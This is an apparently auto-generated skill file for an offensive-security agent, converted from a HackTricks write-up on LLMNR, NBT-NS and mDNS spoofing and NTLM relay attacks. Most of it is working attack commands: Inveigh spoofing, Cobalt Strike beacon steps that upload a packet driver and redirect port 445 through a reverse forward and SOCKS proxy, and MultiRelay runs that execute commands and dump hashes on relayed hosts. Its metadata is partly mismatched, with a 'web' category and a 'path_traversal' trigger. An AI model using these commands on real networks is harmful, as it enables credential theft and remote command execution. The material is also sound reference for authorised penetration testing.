---
id: challenge-spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks-e90128
name: Spoofing LLMNR, NBT-NS, mDNS/DNS and WPAD and Relay Attacks
description: LLMNR, NBT-NS, and mDNS: Microsoft and other operating systems use LLMNR and NBT-NS for local name resolution when DNS fails. Similarly, Apple and Linux systems use mDNS. These protocols are susceptible to interception and spoofing due to their unauthenticated, broadcast nature over UDP. Responder can be used to impersonate services by sending forged responses to hosts querying these protocols. Further information on service impersonation using Responder can be found here.
category: web
triggers: [spoofing llmnr nbt-ns mdns dns and wpad and relay attacks, path_traversal, unknown, spoofing, llmnr, nbt-ns, mdns, dns, wpad, relay]
tools: [python, responder]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-0e21ea591893
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Spoofing LLMNR, NBT-NS, mDNS/DNS and WPAD and Relay Attacks

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-0e21ea591893.json` (`TECH-76C5956A71A2A31B`)
**Source validation:** `imported`

## When to use

- Spoofing LLMNR, NBT-NS, mDNS/DNS and WPAD and Relay Attacks
- path_traversal
- Unknown

## Steps

### 1. Inveigh

Inveigh is a tool for penetration testers and red teamers, designed for Windows systems. It offers functionalities similar to Responder, performing spoofing and man-in-the-middle attacks. The tool has evolved from a PowerShell script to a C# binary, with Inveigh and InveighZero as the main versions. Detailed parameters and instructions can be found in the wiki. Inveigh can be operated through PowerShell: Or executed as a C# binary:

```bash
Invoke-Inveigh -NBNS Y -ConsoleOutput Y -FileOutput Y
```

### 2. Inveigh (command 2)

Inveigh is a tool for penetration testers and red teamers, designed for Windows systems. It offers functionalities similar to Responder, performing spoofing and man-in-the-middle attacks. The tool has evolved from a PowerShell script to a C# binary, with Inveigh and InveighZero as the main versions. Detailed parameters and instructions can be found in the wiki. Inveigh can be operated through PowerShell: Or executed as a C# binary:

```bash
Inveigh.exe
```

### 3. 445 Port Forwarding and Tunneling

In scenarios where direct network introduction isn't feasible, traffic on port 445 needs to be forwarded and tunneled. Tools like PortBender help in redirecting port 445 traffic to another port, which is essential when local admin access is available for driver loading. PortBender setup and operation in Cobalt Strike:

```bash
Cobalt Strike -> Script Manager -> Load (Select PortBender.cna)

beacon> cd C:\Windows\system32\drivers # Navigate to drivers directory
beacon> upload C:\PortBender\WinDivert64.sys # Upload driver
beacon> PortBender redirect 445 8445 # Redirect traffic from port 445 to 8445
beacon> rportfwd 8445 127.0.0.1 445 # Route traffic from port 8445 to Team Server
beacon> socks 1080 # Establish a SOCKS proxy on port 1080

# Termination commands
beacon> jobs
beacon> jobkill 0
beacon> rportfwd stop 8445
beacon> socks stop
```

### 4. MultiRelay Operation

MultiRelay is executed from the _/usr/share/responder/tools_ directory, targeting specific IPs or users. These tools and techniques form a comprehensive set for conducting NTLM Relay attacks in various network environments.

```bash
python MultiRelay.py -t  -u ALL # Relay all users
python MultiRelay.py -t  -u ALL -c whoami # Execute command
python MultiRelay.py -t  -u ALL -d # Dump hashes

# Proxychains for routing traffic
```

## Placeholders to review

`NBNS`, `SOCKS`, `ALL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
